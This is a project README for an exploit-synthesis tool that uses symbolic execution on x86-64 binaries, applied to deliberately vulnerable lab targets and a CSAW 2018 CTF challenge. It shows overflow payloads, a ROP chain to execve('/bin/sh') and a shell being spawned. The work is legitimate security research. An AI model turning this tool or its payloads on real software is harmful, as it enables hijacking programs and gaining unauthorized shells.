# Sledge

[![tests](https://github.com/watanabe-hsad/sledge/actions/workflows/ci.yml/badge.svg)](https://github.com/watanabe-hsad/sledge/actions/workflows/ci.yml)

**English** | [中文](README.zh-CN.md)

**Symbolic execution and exploit synthesis for real x86-64 binaries — Mach-O and
static ELF, built from scratch.** Its own Mach-O/ELF loaders, x86-64 decoder,
CPU interpreter, bit-blaster and CDCL SAT solver. No capstone, no unicorn, no
angr, no z3.

Point it at a compiled vulnerable program and it returns the exact bytes that
take over the saved return address or a function pointer. Then it replays those
bytes on the real CPU — the binary prints its own flag, or spawns a shell.

```
$ python3 -m sledge run targets/bin/stack_smash --goal hijack:win
[+] PATH FOUND: control-flow hijack -> rip = 0x1000002d0 (win)
    input      : 3f000000000000000000000000000000000000000000000000d00200000100...
    controlled : input bytes [25, 26, 27, 28, 29, 30, 31, 32]
    verified   : yes -- concrete x86-64 run executed 0x1000002d0
    stdout     : 'FLAG{x64_owned}\n'
    cost       : 65 states, 64 forks, 128 feasibility queries, 0 conflicts, 0.04s
```

```
$ python3 -m sledge run targets/linux/bin/getit_port --goal hijack:give_shell \
      --engine concolic --input-size 64
[+] PATH FOUND: control-flow hijack -> rip = 0x401000 (give_shell)
    input      : 000000000000000000000000000000000000000000000000000000000000000000...
    controlled : input bytes [40, 41, 42, 43, 44, 45, 46, 47]
    verified   : yes -- concrete x86-64 run execve syscall reached
    cost       : 1 states, 0 forks, 0 feasibility queries, 0 conflicts, 0.03s
```

## Results

| target | format | type | engine | goal | cost | native proof |
|---|---|---|---|---|---|---|
| `stack_smash` (-O0) | Mach-O | unguarded stack copy | fork | `hijack:win` | 65 states / 0.04 s | `FLAG{x64_owned}` |
| `stack_smash_O1` | Mach-O | -O1 partial overwrite | fork | `hijack:win` | 85 states / 0.15 s | `FLAG{x64_owned}` |
| `dispatch` | Mach-O | function pointer overflow | fork | `hijack:win` | 65 states / 0.04 s | `FLAG{x64_dispatch}` |
| `license` | Mach-O | 32-bit hash check | fork | `reach:win` | 2 states / 0.006 s | `FLAG{x64_cracked}` |
| `pointer_call` | ELF | call through symbolic address | **concolic** | `hijack:win` | 1 path / 0.002 s | `FLAG{symaddr}` |
| `getit_port` | ELF | CSAW 2018 `get_it` | **concolic** | `hijack:give_shell` | 1 path / 0.02 s | shell → `PWNED` |
| `mul_overflow` | ELF | check on `n`, copy of `4*n` | fork | `hijack:win` | 118 states / 0.04 s | `FLAG{mul_overflow}` |
| `heap_overflow` | ELF | adjacent-object overflow | fork | `hijack:win` | 1 state / 0.001 s | `FLAG{heap_overflow}` |
| `rop_only` | ELF | no `win`, ROP → `execve` | **rop** | `rop` | offset 72 / 9 words | shell → `PWNED` |

`python3 bench/run.py` runs the whole corpus (including a deliberate
fork-engine refusal) and writes [`bench/RESULTS.md`](bench/RESULTS.md).

Random search (`sledge fuzz`) against the same binaries: 20,000 inputs per
target, **0** goal hits. It crashes the stack overflow 12,213 times and never
turns that into a controlled jump.

## Symbolic addresses

The fork engine only executes paths whose memory addresses are concrete; a
load like `*(void **)(payload + off)` with symbolic `off` aborts the path. That
is the honest boundary of a bit-vector-only engine.

Sledge adds a **concolic engine** for exactly this case. Execution still tracks
64-bit bit-vectors, but every operand that must be concrete (load/store
address, syscall argument, shift count) is evaluated under a model of the input.
When a path ends, the model is refined by solving, and the whole path is
**re-executed from a fresh state** — so a model change re-resolves every address.

```
$ python3 -m sledge run targets/linux/bin/pointer_call --goal hijack:win --input-size 72
[-] no path found (exhausted)          # fork engine: symbolic address
    states=1 forks=0 clauses=0 elapsed=0.1s

$ python3 -m sledge run targets/linux/bin/pointer_call --goal hijack:win \
      --engine concolic --input-size 72
[+] PATH FOUND: control-flow hijack -> rip = 0x401028 (win)
    controlled : input bytes [8, 9, 10, 11, 12, 13, 14, 15]
    verified   : yes -- concrete x86-64 run executed 0x401028
    stdout     : 'FLAG{symaddr}\n'
```

Soundness is enforced the same way as everywhere else: the model is replayed on
the concrete interpreter (and natively) before anything is reported. This is
concolic concretisation, not array theory — the limits section says so.

## ROP synthesis: no `win` function

When the binary has no convenient target, Sledge builds the chain itself:

```
$ python3 -m sledge rop targets/linux/bin/rop_only
[+] ROP chain -> execve("/bin/sh"): rip offset 72
    0x1001240  g_pop_rdi
    0x1000190  g_binsh
    0x1001242  g_pop_rsi
    0x10022f0  g_argv
    0x1001244  g_pop_rdx
    0x0
    0x1001246  g_pop_rax
    0x3b
    0x1001248  g_syscall
    verified   : yes -- concrete execve (rax=59)
```

1. **Gadgets** are discovered by decoding from every byte offset of executable
   segments with the engine's own decoder (gadgets start mid-instruction).
2. **The overwrite offset** comes from symbolic execution: the engine reports
   exactly which input bytes land on the saved RIP (72 here).
3. The chain is laid out, replayed on the concrete interpreter, and checked for
   `execve` with `rax=59` and `rdi -> "/bin/sh"`. `sledge rop --native` then runs
   the same payload on the real CPU; the shell executes `echo PWNED`.

## Real CTF: CSAW 2018 Quals `get_it`

`challenges/csaw2018_getit/` contains the published challenge source: a 32-byte
`gets()` buffer in `main`, and `give_shell()` which runs `system("/bin/sh")`.
The original binary is a **dynamically linked glibc executable**, which this
loader deliberately refuses (no dyld/ld.so, no libc). So the unchanged source is
linked against `runtime.c`, a freestanding `_start`/`gets`/`puts`/`system`
implemented with raw Linux syscalls only.

```
$ python3 -m sledge run targets/linux/bin/getit_port --goal hijack:give_shell \
      --engine concolic --input-size 64
[+] PATH FOUND: control-flow hijack -> rip = 0x401000 (give_shell)
    controlled : input bytes [40, 41, 42, 43, 44, 45, 46, 47]
    verified   : yes -- concrete x86-64 run execve syscall reached
```

The engine discovers the 32+8 offset itself. Replaying the same payload on the
real binary (Docker, x86-64) spawns the shell and executes the rest of stdin:

```
$ cat payload.bin; echo 'echo PWNED' | docker run --rm -i --platform linux/amd64 \
    -v $PWD:/w:ro -w /w alpine:3.20 ./getit_port
Do you understand gets?
PWNED
```

## Architecture

```mermaid
flowchart LR
    BIN["Mach-O · static ELF"] --> L["loader<br/>segments · symbols"]
    L --> D["x86-64 decoder<br/>ModRM/SIB/REX/rip-rel"]
    D --> C["concrete interpreter<br/>bit-exact flags · syscalls"]
    D --> S["symbolic engine<br/>64-bit bit-vectors"]
    S --> F["fork explorer<br/>feasibility pruning"]
    S --> CO["concolic explorer<br/>model-guided addresses"]
    F --> BB["bit-blaster → CDCL solver"]
    CO --> BB
    BB -->|model| I["input bytes"]
    I --> C
    C -->|"executed target / execve"| P["verified proof"]
    C -. "differential fuzz" .-> R["real CPU (Rosetta / Linux)"]
    D -. "boundary oracle" .-> O["objdump / llvm-objdump"]
```

**Loaders** (`macho.py`, `elf.py`) parse segments, sections, symbols and entry
points into a common interface; dynamic executables are rejected instead of
approximated. **Decoder** (`x86.py`) covers the integer subset compilers emit.
**CPU** (`cpu.py`) implements bit-exact flags, sub-register writes, and both the
macOS and Linux syscall ABIs (`read`/`write`/`exit`/`execve`). **Engines**
(`sym.py`) share one instruction semantics: the fork explorer for concrete
addresses, the concolic explorer for symbolic ones.

## Verification: independent oracles

| oracle | scope | result |
|---|---|---|
| `objdump` / `llvm-objdump` | every instruction boundary, 9 binaries | **724/724** exact |
| real x86-64 CPU (Rosetta) | interpreter vs hardware, 4 Mach-O binaries × 100 inputs | **400/400** agree |
| real x86-64 CPU (Linux/Docker) | synthesized exploits | flag printed / shell spawned |
| concrete replay | every reported finding | only `verified=yes` is reported |

```
$ python3 -m unittest discover -s tests -t .
Ran 42 tests in 2.3s
OK
```

CI runs on Linux: it rebuilds the ELF targets with gcc, runs the full suite with
native ELF execution, and executes every demo. Native Mach-O tests need macOS +
Rosetta and skip elsewhere; the committed Mach-O fixtures are the exact outputs
of `targets/build.sh`.

## Usage

```bash
# Mach-O targets
sh targets/build.sh
python3 -m sledge info   targets/bin/stack_smash
python3 -m sledge disasm targets/bin/stack_smash
python3 -m sledge run    targets/bin/stack_smash --goal hijack:win
python3 -m sledge run    targets/bin/license     --goal reach:win

# Linux ELF targets (Docker on macOS, gcc on Linux)
sh targets/linux/build.sh
python3 -m sledge run targets/linux/bin/pointer_call --goal hijack:win \
        --engine concolic --input-size 72
python3 -m sledge run targets/linux/bin/getit_port --goal hijack:give_shell \
        --engine concolic --input-size 64
python3 -m sledge rop targets/linux/bin/rop_only --native
# cross-checks
python3 -m sledge diff targets/bin/stack_smash --trials 200
python3 -m sledge fuzz targets/bin/license --goal reach:win --trials 20000
```

Goals: `hijack`, `hijack:SYMBOL`, `reach:SYMBOL`, `execve`. `--json` emits the
witness (input hex, target, controlled offsets, replay result, solver stats).
`--engine concolic` enables model-guided address concretisation.

## Supported subset

`mov`, `lea`, `add/adc/sub/sbb/and/or/xor/cmp/test`, `inc/dec/neg/not`,
`shl/shr/sar` (constant counts), `imul`, `movzx`, `movsx`, `movsxd`,
`cdqe/cwde/cqo/cdq`, `setcc`, `cmovcc`, `push/pop`, `call/ret/jmp/jcc/leave`,
`nop` (incl. multi-byte), `syscall`. Memory: concrete addresses in fork mode;
model-concretised addresses in concolic mode.

## Limits (deliberate and enforced)

* **No dynamic linking.** glibc/ld.so startup is out of scope; the original
  `get_it` binary cannot be loaded, only the freestanding port. ELF support is
  static `ET_EXEC` only.
* **Symbolic addresses are concolic, not a theory.** Arrays are handled by
  re-execution under a model, not by an SMT array solver; path explosion is
  bounded by `--max-paths`.
* No SSE/x87/floating point, no `div`/`idiv`, no one-operand `imul`; unsupported
  instructions abort the path and are counted.
* Syscalls: `read`/`write`/`exit`/`execve`; only `read(0, ...)` is symbolic.
* **The ROP planner targets `execve("/bin/sh")`** from a fixed recipe: it needs
  `pop rdi/rsi/rdx/rax; ret` and `syscall; ret`, plus a `/bin/sh` string. It is
  not a general ROP compiler.
* Single-threaded, one shared solver; forks copy the sparse memory map.
* Not an angr replacement: a small, auditable engine whose claims are checked
  against independent oracles.

MIT licensed.
